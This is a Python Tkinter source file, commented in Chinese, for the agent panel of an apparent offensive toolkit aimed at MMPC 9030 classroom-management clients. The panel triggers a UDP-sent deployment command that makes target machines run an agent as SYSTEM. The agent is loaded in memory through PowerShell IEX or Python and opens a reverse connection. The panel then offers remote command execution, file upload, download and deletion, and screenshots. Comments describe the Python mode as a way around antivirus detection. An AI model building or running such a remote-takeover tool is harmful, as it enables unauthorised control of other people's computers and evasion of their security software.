# -*- coding: utf-8 -*-
"""9030 SYSTEM Agent 面板：投放与连接、命令终端、文件浏览、传输进度与会话日志。"""
from __future__ import annotations

import json
import os
import threading
import tkinter as tk
from tkinter import filedialog, ttk

from oseasy_toolkit.features import agent_py as AP
from oseasy_toolkit.features import mmpc9030 as S
from oseasy_toolkit.features import prefs
from oseasy_toolkit.app.gui.widgets import (LogPanel, ask_text, labeled_entry,
                                            trim_text)


def _norm_remote(path):
    """规范化 Windows 远端路径（R34）。

    统一反斜杠、折叠重复分隔符（保留 UNC 前导 \\）、盘符根补回尾部反斜杠。
    远端默认值此前写成 r"C:\\Windows"（实际是两个反斜杠），↑ 会算出畸形路径。
    """
    p = (path or "").strip().replace("/", "\\")
    if not p:
        return p
    unc = p.startswith("\\\\")
    if unc:
        p = p[2:]
    while "\\\\" in p:
        p = p.replace("\\\\", "\\")
    p = p.rstrip("\\")
    if not p:
        p = "\\"
    if unc:
        return "\\\\" + p
    if len(p) == 2 and p[1] == ":":
        return p + "\\"
    return p



def _stop_with_timeout(label, fn, log, timeout=2.0):
    """在子线程里关服务并限时等待，结果回主线程写日志（R36）。

    退出时既不能冻结界面，也要尽量把 listener / HTTP 服务端关干净；
    session.stop() 内部按 0.5s 轮询，串行关多个服务可能超过 1 秒。
    """
    err = []

    def run():
        try:
            fn()
        except Exception as exc:
            err.append(exc)

    thread = threading.Thread(target=run, name="shutdown-" + label, daemon=True)
    thread.start()
    thread.join(timeout)
    if thread.is_alive():
        if log is not None:
            log.log("%s 超过 %.1fs 未关闭，已放弃等待" % (label, timeout), "warn")
        return False
    if err:
        if log is not None:
            log.log("%s 关闭失败: %s" % (label, err[0]), "err")
        return False
    return True



class AgentPanel(ttk.Frame):
    """SYSTEM Agent 面板：投放与连接、命令终端、文件浏览、会话日志、传输进度。

    装配层（Mmpc9030Tab）只负责把它挂进 Notebook，并注入三项共享依赖：
      log          9030 命令页的日志面板（投放/连接失败要在主页可见处留痕）
      auth_var     「已获授权」勾选变量（与命令页同一份授权状态，不复制）
      initial_host Agent 页「目标」初值（取命令页「目标/批量」的第一个）
    其余状态（agent/session/文件列表/传输进度）全部由本面板自己持有。
    """

    def __init__(self, parent, app, log, auth_var, initial_host=""):
        ttk.Frame.__init__(self, parent)
        self.app = app
        self.log = log
        self.v_auth = auth_var
        self._initial_host = initial_host
        self._build_agent()

    AGENT_PRESETS = (
        ("whoami · 当前身份", "whoami"),
        ("hostname · 主机名", "hostname"),
        ("ipconfig · 网络配置", "ipconfig /all"),
        ("systeminfo · 系统信息", "systeminfo"),
        ("ver · 系统版本", "ver"),
        ("tasklist · 进程列表", "tasklist"),
        ("netstat · 监听端口", "netstat -ano | findstr LISTENING"),
        ("query user · 登录用户", "query user"),
        ("sc · 运行中的服务", "sc query state= running"),
        ("netsh · 防火墙状态", "netsh advfirewall show allprofiles state"),
        ("sc oenetlimit · 网络管控服务", "sc query oenetlimit"),
        ("tasklist · 学生端进程", "tasklist | findstr /I \"Student MMPC MultiClient MultiCast\""),
    )

    def _build_agent(self):
        root = self
        self.agent = None
        self.session = None
        self._deploying = False
        self._hist = []
        self._hist_pos = 0
        self._entries = {}
        self._cur_path = ""
        self._watch_stop = threading.Event()
        self._xfer_busy = False
        self._closing = False      # R37：断开/退出进行中，阻止重入
        self._cancelled = False    # R37：投放途中被取消（由 _deploy_sent 回收会话）

        # ---- 投放与连接 ----
        top = ttk.LabelFrame(root, text="投放与连接", padding=6)
        top.grid(row=0, column=0, sticky="we")
        # 「目标/批量」可能是列表，Agent 页初值只取第一个（装配层已算好传入）
        _ahost0 = self._initial_host
        self.v_ahost = tk.StringVar(value=_ahost0)
        labeled_entry(top, "目标", self.v_ahost, width=16, row=0)
        self.btn_deploy = ttk.Button(top, text="投放 Agent", command=self.deploy)
        self.btn_deploy.grid(row=0, column=2, padx=(6, 2))
        self.btn_cancel = ttk.Button(top, text="取消", width=6, command=self.cancel_deploy,
                                     state="disabled")
        self.btn_cancel.grid(row=0, column=3, padx=2)
        self.btn_bye = ttk.Button(top, text="断开", width=6, command=self.disconnect,
                                  state="disabled")
        self.btn_bye.grid(row=0, column=4, padx=2)
        self.lbl_state = ttk.Label(top, text="● 未连接", foreground="#666666")
        self.lbl_state.grid(row=0, column=5, padx=(10, 4))
        ttk.Checkbutton(top, text="已获授权", variable=self.v_auth).grid(
            row=0, column=6, padx=(4, 0))

        adv = ttk.Frame(top)
        adv.grid(row=1, column=0, columnspan=7, sticky="we", pady=(4, 0))
        self.v_auto_port = tk.BooleanVar(value=True)
        ttk.Checkbutton(adv, text="自动端口", variable=self.v_auto_port,
                        command=self._toggle_ports).grid(row=0, column=0, sticky="w")
        self.v_http = tk.StringVar(value="8080")
        self.v_rev = tk.StringVar(value="4444")
        self.v_wait = tk.StringVar(value="120")
        # R55：「回传端口」(exfil) 是幽灵功能——Agent 脚本与 AgentSession 都没用它，
        # 输入框与端口展示一并删除，只留脚本端口/反连端口。
        ttk.Label(adv, text="脚本HTTP").grid(row=0, column=1, padx=(8, 2))
        self.e_http = ttk.Entry(adv, textvariable=self.v_http, width=6)
        self.e_http.grid(row=0, column=2)
        ttk.Label(adv, text="反连").grid(row=0, column=3, padx=(8, 2))
        self.e_rev = ttk.Entry(adv, textvariable=self.v_rev, width=6)
        self.e_rev.grid(row=0, column=4)
        ttk.Label(adv, text="等待(秒)").grid(row=0, column=5, padx=(8, 2))
        self.e_wait = ttk.Entry(adv, textvariable=self.v_wait, width=5)
        self.e_wait.grid(row=0, column=6)
        self.lbl_ports = ttk.Label(adv, text="端口: 自动挑选", foreground="#666666")
        self.lbl_ports.grid(row=0, column=7, padx=(10, 0))

        ttk.Label(adv, text="目标端模式").grid(row=2, column=0, sticky="w", pady=(4, 0))
        self.v_mode = tk.StringVar(value="PowerShell")
        self.cb_mode = ttk.Combobox(adv, textvariable=self.v_mode,
                                    values=["PowerShell", "Python"],
                                    state="readonly", width=11)
        self.cb_mode.grid(row=2, column=1, columnspan=2, sticky="w", pady=(4, 0))
        self.cb_mode.bind("<<ComboboxSelected>>", self._mode_changed)
        ttk.Label(adv, text="解释器").grid(row=2, column=3, padx=(8, 2), pady=(4, 0))
        self.v_interp = tk.StringVar(value="auto")
        self.cb_interp = ttk.Combobox(adv, textvariable=self.v_interp,
                                      values=list(AP.PY_INTERPS), state="disabled",
                                      width=9)
        self.cb_interp.grid(row=2, column=4, sticky="w", pady=(4, 0))
        self.lbl_mode_hint = ttk.Label(
            adv, text="PowerShell：IEX 内存执行，兼容性最好",
            foreground="#666666")
        self.lbl_mode_hint.grid(row=2, column=5, columnspan=5,
                                sticky="w", padx=(8, 0), pady=(4, 0))

        # 目标机 python 的绝对路径。PY 模式在 SYSTEM 里解析不到 PATH 上的
        # python 时（机房里 python 常装在某个用户的 LocalAppData 下），
        # 填一次绝对路径即可，所有配置相同的机器通用。
        ttk.Label(adv, text="解释器路径").grid(row=3, column=0, sticky="w", pady=(4, 0))
        self.v_py_exe = tk.StringVar(value=str(prefs.get("py_exe", "") or ""))
        self.e_py_exe = ttk.Entry(adv, textvariable=self.v_py_exe, width=48)
        self.e_py_exe.grid(row=3, column=1, columnspan=3, sticky="we",
                           padx=(0, 4), pady=(4, 0))
        self.btn_probe = ttk.Button(adv, text="探测", width=6,
                                    command=self.probe_python)
        self.btn_probe.grid(row=3, column=4, sticky="w", pady=(4, 0))
        self.lbl_exe_hint = ttk.Label(
            adv, text="", foreground="#666666")
        self.lbl_exe_hint.grid(row=3, column=5, columnspan=4, sticky="w",
                               padx=(8, 0), pady=(4, 0))

        # 默认关：换 Python 模式就是为了绕开 powershell 报毒，兜底里带 powershell
        # 会把同样的拦截请回来。需要时再手动勾。
        self.v_ps_fallback = tk.BooleanVar(value=bool(prefs.get("ps_fallback", False)))
        self.chk_ps_fallback = ttk.Checkbutton(
            adv, text="失败时回退 PowerShell（会重新引入 powershell 进程，可能被杀软拦截）",
            variable=self.v_ps_fallback)
        self.chk_ps_fallback.grid(row=4, column=0, columnspan=8, sticky="w",
                                  pady=(2, 0))
        self._toggle_ports()
        self._mode_changed()

        # ---- 三个子页 ----
        nb = ttk.Notebook(root)
        nb.grid(row=1, column=0, sticky="nsew", pady=(6, 0))
        self.agent_nb = nb
        self._build_agent_cmd(nb)
        self._build_agent_files(nb)
        self._build_agent_log(nb)

        self.prog = ttk.Progressbar(root, mode="determinate", maximum=100)
        self.prog.grid(row=2, column=0, sticky="we", pady=(4, 0))
        self.lbl_xfer = ttk.Label(root, text="", foreground="#666666")
        self.lbl_xfer.grid(row=3, column=0, sticky="w")
        root.rowconfigure(1, weight=1)
        root.columnconfigure(0, weight=1)

    def _mode_changed(self, _evt=None):
        py = self.v_mode.get() == "Python"
        self.cb_interp.configure(state="readonly" if py else "disabled")
        for w in (getattr(self, "e_py_exe", None), getattr(self, "btn_probe", None),
                  getattr(self, "chk_ps_fallback", None)):
            if w is not None:
                try:
                    w.configure(state="normal" if py else "disabled")
                except tk.TclError:
                    pass
        if py:
            self.lbl_mode_hint.config(
                text="Python：不依赖执行策略；auto 依次尝试 py -3 / python3 / python，全都不行时回退 PowerShell")
            tip = ("SYSTEM 的 PATH 里没有 python 时，填目标机的 python.exe 绝对路径"
                   "（可先点「探测」看结果）") if not self.v_py_exe.get().strip() else ""
            self.lbl_exe_hint.config(text=tip, foreground="#b26a00")
        else:
            self.lbl_mode_hint.config(
                text="PowerShell：IEX 内存执行，兼容性最好")
            self.lbl_exe_hint.config(text="", foreground="#666666")

    def _py_exe(self):
        return self.v_py_exe.get().strip()

    def probe_python(self):
        """把 SYSTEM 视角的 python 探测结果写到目标机的一个文本文件。

        交互式 cmd 里 python 能用 ≠ SYSTEM 能用：kill3.bat 以 SYSTEM 执行，
        用的是系统 PATH。这个按钮把 whoami / where 结果 / 常见目录一次性落盘，
        用户打开文件就能判断是「没装」「只在用户 PATH」还是「Store 别名」。
        """
        if not self.v_auth.get():
            self.log.log("探测目标机需勾选「已获授权」", "err")
            return
        host = self.v_ahost.get().strip()
        if not host:
            self.log.log("请先填写目标 IP", "err")
            return
        cmd = AP.build_py_probe_cmd3()
        marker = AP.PY_PROBE_MARKER
        self._alog("探测命令：%s" % cmd, "dim")
        res = S.deploy_agent_cmd3(host, cmd)
        if res.get("sent"):
            self._alog("已下发探测，结果将写入目标机 %s" % marker, "done")
            self.log.log("探测已下发：到目标机打开 %s 查看 whoami / where python 等结果"
                         % marker, "done")
        else:
            self._alog("探测下发失败: %s" % (res.get("error") or "UDP 发送失败"), "err")

    def _mode(self):
        return "python" if self.v_mode.get() == "Python" else "powershell"

    def _toggle_ports(self):
        state = "disabled" if self.v_auto_port.get() else "normal"
        for w in (self.e_http, self.e_rev):
            w.configure(state=state)

    # ---- 命令终端 ------------------------------------------------------
    def _build_agent_cmd(self, nb):
        f = ttk.Frame(nb, padding=4)
        nb.add(f, text="命令终端")
        bar = ttk.Frame(f)
        bar.grid(row=0, column=0, sticky="we")
        ttk.Label(bar, text="预设").grid(row=0, column=0, sticky="w")
        self.v_preset = tk.StringVar(value="")
        self.cb_preset = ttk.Combobox(bar, textvariable=self.v_preset,
                                      values=[p[0] for p in self.AGENT_PRESETS],
                                      state="readonly", width=26)
        self.cb_preset.grid(row=0, column=1, sticky="w", padx=(4, 8))
        self.cb_preset.bind("<<ComboboxSelected>>", self._preset_pick)
        ttk.Label(bar, text="命令").grid(row=0, column=2, sticky="w")
        self.v_cmd = tk.StringVar(value="whoami")
        self.e_cmd = ttk.Entry(bar, textvariable=self.v_cmd)
        self.e_cmd.grid(row=0, column=3, sticky="we", padx=4)
        self.e_cmd.bind("<Return>", lambda _e: self._exec())
        self.e_cmd.bind("<Up>", self._hist_up)
        self.e_cmd.bind("<Down>", self._hist_down)
        ttk.Button(bar, text="执行", width=7, command=self._exec).grid(row=0, column=4)
        ttk.Button(bar, text="清空输出", width=9,
                   command=self._clear_out).grid(row=0, column=5, padx=(6, 0))
        ttk.Button(bar, text="复制", width=6,
                   command=self._copy_out).grid(row=0, column=6, padx=2)
        ttk.Button(bar, text="保存会话", width=9,
                   command=self._save_out).grid(row=0, column=7, padx=2)
        bar.columnconfigure(3, weight=1)
        ttk.Label(f, text="↑↓ 取历史，Enter 直接执行；命令按 cmd.exe 语法执行（不是 PowerShell），输出为追加模式。",
                  foreground="#666666").grid(row=1, column=0, sticky="w", pady=(2, 2))
        box = ttk.Frame(f)
        box.grid(row=2, column=0, sticky="nsew")
        # 命令终端用黑底终端配色（浅色文字 + 深色选区），与右侧浅色日志区分开
        self.out_text = tk.Text(box, height=14, wrap="word", font=("Consolas", 9),
                                background="#0c0c0c", foreground="#d4d4d4",
                                insertbackground="#ffffff",
                                selectbackground="#264f78", selectforeground="#ffffff",
                                borderwidth=0, highlightthickness=1,
                                highlightbackground="#3c3c3c", highlightcolor="#3c3c3c")
        self.out_text.tag_configure("prompt", foreground="#4ec9b0")   # "$ 命令" 回显
        self.out_text.tag_configure("err", foreground="#f48771")
        obar = ttk.Scrollbar(box, orient="vertical", command=self.out_text.yview)
        self.out_text.configure(yscrollcommand=obar.set)
        self.out_text.grid(row=0, column=0, sticky="nsew")
        obar.grid(row=0, column=1, sticky="ns")
        box.rowconfigure(0, weight=1)
        box.columnconfigure(0, weight=1)
        f.rowconfigure(2, weight=1)
        f.columnconfigure(0, weight=1)
        # R70：右键菜单的「清空」优先读显式注入的回调。终端嵌在 Notebook/Frame 第 6 层，
        # 靠祖先链猜方法名猜不到，菜单里会缺这一项。
        self.out_text._ctx_clear = self._clear_out

    def _preset_pick(self, _evt=None):
        name = self.v_preset.get()
        for label, cmd in self.AGENT_PRESETS:
            if label == name:
                self.v_cmd.set(cmd)
                self.e_cmd.focus_set()
                return

    def _hist_up(self, _evt=None):
        if not self._hist:
            return "break"
        self._hist_pos = max(0, self._hist_pos - 1)
        self.v_cmd.set(self._hist[self._hist_pos])
        return "break"

    def _hist_down(self, _evt=None):
        if not self._hist:
            return "break"
        self._hist_pos = min(len(self._hist), self._hist_pos + 1)
        self.v_cmd.set("" if self._hist_pos >= len(self._hist)
                       else self._hist[self._hist_pos])
        return "break"

    def _exec(self):
        if not self._need():
            return
        cmd = self.v_cmd.get().strip()
        if not cmd:
            return
        self._hist.append(cmd)
        self._hist_pos = len(self._hist)
        self._append_out("\n$ %s\n" % cmd, tag="prompt")
        agent = self.agent
        self._run(lambda: agent.exec_cmd(cmd), on_done=self._append_out)

    def _append_out(self, text, tag=None):
        if text is None:
            return
        if not isinstance(text, str):
            text = json.dumps(text, ensure_ascii=False, default=str)
        # Windows 侧输出是 CRLF，Tk 的 Text 会把 \r 画成小方块，先归一化
        if "\r" in text:
            text = text.replace("\r\n", "\n").replace("\r", "\n")
        tags = (tag,) if tag else ()
        self.out_text.insert("end", text, tags)
        if not text.endswith("\n"):
            self.out_text.insert("end", "\n", tags)
        # R35：终端是只追加控件，不裁剪会随使用时长无限膨胀（与 LogPanel 同一套逻辑）
        trim_text(self.out_text)
        self.out_text.see("end")

    def _clear_out(self):
        self.out_text.delete("1.0", "end")

    def _copy_out(self):
        text = self.out_text.get("1.0", "end").strip()
        self.clipboard_clear()
        self.clipboard_append(text)
        self._alog("已复制输出 %d 字符到剪贴板" % len(text), "info")

    def _save_out(self):
        path = filedialog.asksaveasfilename(defaultextension=".txt",
                                            initialfile="agent_session.txt",
                                            filetypes=[("文本", "*.txt"), ("全部", "*.*")])
        if not path:
            return
        with open(path, "w", encoding="utf-8") as fh:
            fh.write(self.out_text.get("1.0", "end"))
        self._alog("会话已保存 %s" % path, "done")

    # ---- 文件浏览 ------------------------------------------------------
    def _build_agent_files(self, nb):
        f = ttk.Frame(nb, padding=4)
        nb.add(f, text="文件浏览")
        self.agent_files_tab = f
        bar = ttk.Frame(f)
        bar.grid(row=0, column=0, sticky="we")
        ttk.Label(bar, text="路径").grid(row=0, column=0, sticky="w")
        # R34：raw 字符串里写 "\\" 实际是两个字面反斜杠，默认路径会畸形
        self.v_remote_path = tk.StringVar(value=r"C:\Windows")
        self.e_path = ttk.Entry(bar, textvariable=self.v_remote_path)
        self.e_path.grid(row=0, column=1, sticky="we", padx=4)
        self.e_path.bind("<Return>", lambda _e: self._enter_path())
        ttk.Button(bar, text="↑", width=3, command=self._up_dir).grid(row=0, column=2)
        ttk.Button(bar, text="进入", width=6,
                   command=self._enter_path).grid(row=0, column=3, padx=2)
        ttk.Button(bar, text="刷新", width=6,
                   command=self._refresh).grid(row=0, column=4, padx=2)
        bar.columnconfigure(1, weight=1)

        box = ttk.Frame(f)
        box.grid(row=1, column=0, sticky="nsew", pady=(4, 0))
        self.tree_files = ttk.Treeview(box, columns=("name", "size", "mtime"),
                                       show="headings", height=10)
        for col, width in (("name", 320), ("size", 90), ("mtime", 150)):
            self.tree_files.heading(col, text=col)
            self.tree_files.column(col, width=width, anchor="w")
        fbar = ttk.Scrollbar(box, orient="vertical", command=self.tree_files.yview)
        self.tree_files.configure(yscrollcommand=fbar.set)
        self.tree_files.grid(row=0, column=0, sticky="nsew")
        fbar.grid(row=0, column=1, sticky="ns")
        self.tree_files.bind("<Double-1>", self._open_selected)
        self.tree_files.bind("<Return>", self._open_selected)
        box.rowconfigure(0, weight=1)
        box.columnconfigure(0, weight=1)

        btns = ttk.Frame(f)
        btns.grid(row=2, column=0, sticky="we", pady=(4, 0))
        for text, fn in (("下载", self._download), ("上传", self._upload),
                         ("新建目录", self._mkdir), ("重命名", self._rename),
                         ("复制到", self._copy_to), ("删除", self._delete),
                         ("截图", self._shot), ("复制路径", self._copy_remote)):
            ttk.Button(btns, text=text, command=fn).pack(side="left", padx=(0, 4))
        self.lbl_files = ttk.Label(f, text="双击目录进入，双击文件下载", foreground="#666666")
        self.lbl_files.grid(row=3, column=0, sticky="w", pady=(2, 0))
        f.rowconfigure(1, weight=1)
        f.columnconfigure(0, weight=1)

    def _build_agent_log(self, nb):
        f = ttk.Frame(nb, padding=4)
        nb.add(f, text="会话日志")
        self.alog = LogPanel(f, height=14)
        self.alog.pack(fill="both", expand=True)
        ttk.Button(f, text="清空", command=self.alog.clear).pack(anchor="e", pady=(4, 0))

    # ---- 状态与投放 ----------------------------------------------------
    def _agent_state(self, text, color="#666666"):
        self.lbl_state.config(text=text, foreground=color)

    def _alog(self, text, tag="info"):
        panel = getattr(self, "alog", None)
        if panel is not None:
            self.app.bg.post(lambda: panel.log(text, tag))

    def deploy(self):
        if not self.v_auth.get():
            self.log.log("投放 Agent 需勾选「已获授权」", "err")
            return
        if self._deploying:
            self.log.log("正在投放中，请等待或点「取消」", "warn")
            return
        host = self.v_ahost.get().strip()
        if not host:
            self.log.log("请先填写目标 IP", "err")
            return
        try:
            wait = max(10, int(self.v_wait.get() or 120))
        except ValueError:
            wait = 120
        auto = self.v_auto_port.get()
        try:
            http = 0 if auto else int(self.v_http.get() or 8080)
            rev = 0 if auto else int(self.v_rev.get() or 4444)
        except ValueError:
            self.log.log("端口必须是整数", "err")
            return
        ip = self.app.local_ip()
        self._deploying = True
        self._cancelled = False
        self.btn_deploy.config(state="disabled")
        self.btn_cancel.config(state="normal")
        self._agent_state("● 投放中…", "#b26a00")
        self._alog("本机地址 %s；目标 %s" % (ip, host), "info")

        mode = self._mode()
        interp = self.v_interp.get() or "auto"
        py_exe = self._py_exe()
        if mode == "python":
            self._alog("目标端模式：%s（解释器 %s%s）"
                       % (mode, py_exe or interp,
                          "，绝对路径" if py_exe else ""), "info")
            prefs.put("py_exe", py_exe)
            prefs.put("ps_fallback", bool(self.v_ps_fallback.get()))
        else:
            self._alog("目标端模式：%s" % mode, "info")

        # R37：旧会话在主线程取出后交给 worker 关，避免主线程阻塞、也避免
        # 投放线程与「断开」交叉写 self.session
        old_session, self.session = self.session, None

        def work():
            if old_session is not None:
                try:
                    old_session.stop()
                except Exception as exc:
                    self._alog("回收上一轮会话失败: %s" % exc, "warn")
            # R55：exfil_port 参数随回传端口功能一起删除（服务端默认 0）
            sess = S.AgentSession(bind="0.0.0.0", http_port=http, rev_port=rev,
                                  accept_timeout=wait,
                                  on_log=self._alog, on_agent=self._agent_ready,
                                  mode=mode, interp=interp, py_exe=py_exe,
                                  ps_fallback=bool(self.v_ps_fallback.get()))
            ports = sess.start(ip)
            cmd3 = sess.cmd3(ip)
            # 把真正下发的命令行写进日志：解释器/路径/兜底是否成型一眼可见，
            # 不必再去翻代码猜「为什么等不到反连」。
            self._alog("下发命令：%s" % cmd3, "dim")
            res = S.deploy_agent_cmd3(host, cmd3)
            return sess, ports, res

        self.app.bg.submit(work, on_done=self._deploy_sent, on_error=self._deploy_failed)

    def _deploy_sent(self, payload):
        sess, ports, res = payload
        if self._cancelled:
            # 取消发生在投放途中：刚建好的服务端立刻回收，不再改界面
            self.app.bg.submit(sess.stop, on_done=lambda _r: None,
                               on_error=lambda e: self._alog("回收投放服务失败: %s" % e, "err"))
            return
        self.session = sess
        # R55：只显示脚本端口 / 反连端口（回传端口已随幽灵功能删除）
        self.lbl_ports.config(text="端口: 脚本 %d / 反连 %d · %s"
                             % (ports["http"], ports["rev"],
                                "Python" if self._mode() == "python" else "PowerShell"))
        self._alog("killallproc → sent=%s err=%s" % (res.get("sent"), res.get("error")),
                   "warn" if not res.get("sent") else "info")
        if not res.get("sent"):
            self._deploy_failed(IOError(res.get("error") or "UDP 发送失败"))
            return
        self._agent_state("● 等待反连…", "#b26a00")
        self._start_countdown(ports["rev"])

    def _deploy_failed(self, exc):
        self._deploying = False
        self.btn_deploy.config(state="normal")
        self.btn_cancel.config(state="disabled")
        self._agent_state("● 投递失败", "#b00020")
        self._alog("投放失败: %s" % exc, "err")
        self.log.log("Agent 投放失败: %s" % exc, "err")

    def _start_countdown(self, rev_port):
        # Tk 变量必须在主线程读取（工作线程读 StringVar 会偶发假死）
        try:
            limit = max(10, int(self.v_wait.get() or 120))
        except (AttributeError, ValueError):
            limit = 120

        def loop():
            for left in range(limit, 0, -1):
                if self.agent is not None or self.session is None:
                    return
                tag = "#b26a00"
                self.app.bg.post(lambda l=left: self._agent_state(
                    "● 等待反连 %ds（端口 %d）" % (l, rev_port), tag))
                if self._watch_stop.wait(1.0):
                    return
            if self.agent is None:
                self.app.bg.post(lambda: self._deploy_timeout())
        self._watch_stop.clear()
        threading.Thread(target=loop, name="agent-countdown", daemon=True).start()

    def _deploy_timeout(self):
        self._deploying = False
        self.btn_deploy.config(state="normal")
        self.btn_cancel.config(state="disabled")
        self._agent_state("● 反连超时", "#b00020")
        self._alog("等待反连超时：检查目标是否能访问本机端口、PowerShell 是否被策略拦截；"
                   "可点「投放 Agent」重试", "err")

    def _agent_ready(self, agent):
        self.agent = agent
        self.app.bg.post(self._on_online)

    def _on_online(self):
        self._deploying = False
        self._watch_stop.set()
        self.btn_deploy.config(state="normal")
        self.btn_cancel.config(state="disabled")
        self.btn_bye.config(state="normal")
        greeting = (self.agent.greeting or "").replace("HELLO ", "")
        self._agent_state("● 已连接 %s" % greeting, "#1e7b34")
        self._alog("Agent 在线: %s" % greeting, "done")
        self._append_out("[已连接] %s\n" % greeting)
        self._start_watch()
        self._refresh(initial=True)

    def _start_watch(self):
        self._watch_stop.clear()

        def loop():
            while not self._watch_stop.wait(5.0):
                agent = self.agent
                if agent is None:
                    return
                if not agent.ping(3.0):
                    self.app.bg.post(self._on_lost)
                    return
        threading.Thread(target=loop, name="agent-watch", daemon=True).start()

    def _on_lost(self):
        self._agent_state("● 连接已断开", "#b00020")
        self._alog("Agent 心跳失败，连接已断开（可重新投放）", "err")
        self.btn_bye.config(state="disabled")
        self.agent = None

    def cancel_deploy(self):
        self._watch_stop.set()
        self._deploying = False
        # 取消途中才建好的会话由 _deploy_sent 回收（R37 竞态）
        self._cancelled = True
        session, self.session = self.session, None
        self.btn_deploy.config(state="normal")
        self.btn_cancel.config(state="disabled")
        self._agent_state("● 已取消", "#666666")
        self._alog("已取消投放并关闭本地服务", "warn")
        if session is not None:
            # session.stop() 是串行关多个服务（0.5s 轮询），不能放主线程
            self.app.bg.submit(session.stop, on_done=lambda _r: None,
                               on_error=lambda e: self._alog("关闭投放服务失败: %s" % e, "err"))

    def disconnect(self):
        """断开 Agent（R37）。

        串行关 listener + 两个 HTTP 服务端（shutdown 轮询 0.5s）会冻结界面
        0.5-1.5 秒：主线程只收引用并切 UI，真正的关闭丢到后台线程，_closing 防重入，
        也不再和投放线程交叉写 self.session。
        """
        if self._closing:
            return
        self._closing = True
        self._watch_stop.set()
        agent, session = self.agent, self.session
        self.agent = None
        self.session = None
        self.btn_bye.config(state="disabled")
        self.btn_deploy.config(state="normal")
        self._agent_state("● 未连接", "#666666")
        self._alog("已断开 Agent 连接", "info")

        def work():
            if agent is not None:
                try:
                    agent.bye()
                except Exception as exc:
                    self._alog("发送退出指令失败: %s" % exc, "warn")
                try:
                    agent.close()
                except Exception as exc:
                    self._alog("关闭 Agent 连接失败: %s" % exc, "err")
            if session is not None:
                session.stop(close_agent=False)
            return True

        def done(_r):
            self._closing = False

        def failed(exc):
            self._closing = False
            self._alog("断开时回收服务失败: %s" % exc, "err")

        self.app.bg.submit(work, on_done=done, on_error=failed)

    # ---- 通用执行封装 --------------------------------------------------
    def _need(self):
        if self.agent is None or not getattr(self.agent, "alive", True):
            self.log.log("Agent 未连接，请先投放", "err")
            self._agent_state("● 未连接", "#666666")
            return False
        return True

    def _run(self, fn, on_done=None):
        def work():
            return fn()
        self.app.bg.submit(work, on_done=on_done,
                           on_error=lambda exc: self._alog("失败: %s" % exc, "err"))

    # ---- 文件操作 ------------------------------------------------------
    def _enter_path(self):
        self._refresh()

    def _refresh(self, initial=False):
        if not self._need():
            return
        path = self.v_remote_path.get().strip()
        if initial and not path:
            path = self.agent.pwd()
            self.v_remote_path.set(path)
        agent = self.agent

        def work():
            if initial or not path:
                return agent.pwd(), agent.ls(agent.pwd())
            return path, agent.ls(path)

        self._run(work, on_done=self._fill_files)

    def _fill_files(self, payload):
        path, entries = payload
        path = _norm_remote(path)
        self._cur_path = path
        self.v_remote_path.set(path)
        self._entries = {}
        self.tree_files.delete(*self.tree_files.get_children())
        for idx, entry in enumerate(entries):
            iid = "f%d" % idx
            self._entries[iid] = entry
            self.tree_files.insert("", "end", iid=iid, values=(
                entry["name"],
                "目录" if entry["dir"] else S.natural_size(entry["size"]),
                S.ticks_to_str(entry["ticks"])))
        self.lbl_files.config(text="%s · %d 项（双击目录进入 / 双击文件下载）"
                              % (path, len(entries)))

    def _up_dir(self):
        if not self._need():
            return
        # 统一规范化：避免默认值/手工输入里的双反斜杠让 remote_parent 算出畸形路径
        self.v_remote_path.set(_norm_remote(S.remote_parent(self.v_remote_path.get().strip())))
        self._refresh()

    def _selected_entry(self, quiet=True):
        sel = self.tree_files.selection()
        if not sel:
            if not quiet:
                self._alog("请先在列表里选中一项", "warn")
            return None
        return self._entries.get(sel[0])

    def _selected_remote(self):
        entry = self._selected_entry(quiet=False)
        if entry is None:
            return None
        return S.remote_join(self._cur_path, entry["name"])

    def _open_selected(self, _evt=None):
        entry = self._selected_entry()
        if entry is None:
            return
        if entry["dir"]:
            self.v_remote_path.set(S.remote_join(self._cur_path, entry["name"]))
            self._refresh()
        else:
            self._download()

    def _download(self):
        if not self._need():
            return
        remote = self._selected_remote()
        if not remote:
            return
        entry = self._selected_entry()
        local = filedialog.asksaveasfilename(initialfile=entry["name"])
        if not local:
            return
        agent = self.agent
        size = entry["size"]
        self._xfer_start("下载 %s (%s)" % (entry["name"], S.natural_size(size)))
        self._run(lambda: agent.download(remote, local, size=size,
                                        progress=self._progress),
                  on_done=lambda n: self._xfer_done("下载完成 %s，%s"
                                                    % (local, S.natural_size(n))))

    def _upload(self):
        if not self._need():
            return
        local = filedialog.askopenfilename()
        if not local:
            return
        name = os.path.basename(local)
        remote = S.remote_join(self._cur_path, name)
        agent = self.agent
        self._xfer_start("上传 %s → %s" % (name, remote))
        self._run(lambda: agent.put_file(local, remote, progress=self._progress),
                  on_done=lambda n: self._after_upload(n, remote))

    def _after_upload(self, sent, remote):
        self._xfer_done("上传完成 %s，%s" % (remote, S.natural_size(sent)))
        self._refresh()

    def _mkdir(self):
        if not self._need():
            return
        name = self._ask("新建目录", "目录名")
        if not name:
            return
        remote = S.remote_join(self._cur_path, name)
        agent = self.agent
        self._run(lambda: agent.op("MKDIR", remote),
                  on_done=lambda _r: self._op_done("已创建 %s" % remote))

    def _rename(self):
        if not self._need():
            return
        entry = self._selected_entry(quiet=False)
        if entry is None:
            return
        new = self._ask("重命名", "新名称", initial=entry["name"])
        if not new or new == entry["name"]:
            return
        src = S.remote_join(self._cur_path, entry["name"])
        dst = S.remote_join(self._cur_path, new)
        if not self.app.confirm("重命名\n%s\n→ %s" % (src, dst)):
            return
        agent = self.agent
        self._run(lambda: agent.op("REN", src, dst),
                  on_done=lambda _r: self._op_done("已重命名为 %s" % dst))

    def _copy_to(self):
        if not self._need():
            return
        remote = self._selected_remote()
        if not remote:
            return
        target_dir = self._ask("复制到", "目标目录", initial=self._cur_path)
        if not target_dir:
            return
        if not self.app.confirm("复制\n%s\n→ %s" % (remote, target_dir)):
            return
        agent = self.agent
        self._run(lambda: agent.op("CP", remote, target_dir),
                  on_done=lambda _r: self._op_done("已复制到 %s" % target_dir))

    def _delete(self):
        if not self._need():
            return
        entry = self._selected_entry(quiet=False)
        if entry is None:
            return
        remote = S.remote_join(self._cur_path, entry["name"])
        kind = "目录（含全部内容）" if entry["dir"] else "文件"
        if not self.app.confirm("删除%s\n%s\n\n此操作不可恢复，确定继续？" % (kind, remote)):
            return
        agent = self.agent
        self._run(lambda: agent.op("RM", remote),
                  on_done=lambda _r: self._after_delete(remote))

    def _after_delete(self, remote):
        self._op_done("已删除 %s" % remote)
        self._refresh()

